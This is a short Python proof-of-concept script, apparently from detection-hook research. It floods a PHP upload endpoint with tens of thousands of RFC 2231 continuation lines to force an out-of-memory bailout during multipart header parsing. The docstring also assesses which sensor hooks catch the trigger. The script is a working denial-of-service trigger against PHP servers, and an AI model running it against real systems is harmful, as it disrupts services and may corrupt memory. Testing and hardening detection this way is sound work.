#!/usr/bin/env python3
"""trigger-header-continuation.py

Pressures PHP into OOM-bailout INSIDE multipart_buffer_headers() by sending
many RFC 2231 continuation lines in one MIME part's Content-Disposition.
PHP accumulates them into a reallocating header-assembly buffer; when the
buffer realloc hits memory_limit, _zend_bailout fires while a smart_str /
zend_string is in a half-grown state.

Critically, this OOM happens BEFORE rfc1867_register_variable_ex is ever
called -- so a rfc1867-variable hook (proposed) cannot see it either.
Only a hook at the header-parse layer catches this trigger pre-corruption.

Hook coverage (unpatched PHP, e.g. 8.5.4):

  session-callback hook (php2shell_sensor): MISS
      the field name is never fully assembled; the callback is not reached.
  zend-bailout hook (php_sensor): FIRES on OOM.  Same detect-vs-SIGKILL
      race caveat.
  rfc1867-variable hook (proposed): MISS -- OOM happens upstream of
      rfc1867_register_variable_ex, in the header-parse code path.
  rfc1867-header hook (proposed): FIRES on self->bytes_in_buffer or the
      continuation-line count exceeding threshold; clamps buffer to 512 B;
      the parser treats the MIME part as having empty headers and skips it.

Usage:
    ./trigger-header-continuation.py http://target:port/upload.php [n]

Default n = 50000 continuation lines of 200 B each (~10 MB assembled).
"""
import sys, requests

def main():
    if len(sys.argv) < 2:
        print(__doc__); sys.exit(1)
    target = sys.argv[1]
    n      = int(sys.argv[2]) if len(sys.argv) > 2 else 50_000

    chunks = [f' name*{i}=' + ('A' * 200) + ';\r\n' for i in range(n)]
    disposition = (
        'Content-Disposition: form-data;\r\n'
        + ''.join(chunks)
        + ' filename="x"\r\n'
    )
    body = (
        b'--X\r\n'
        + disposition.encode()
        + b'\r\nv\r\n--X--\r\n'
    )
    print(f'[*] POST {target}  cont_lines={n:,}  body_len={len(body):,}')
    r = requests.post(target,
        headers={'Content-Type': 'multipart/form-data; boundary=X'},
        data=body, timeout=30)
    print(f'[*] status={r.status_code}  resp_len={len(r.text)}')

if __name__ == '__main__':
    main()
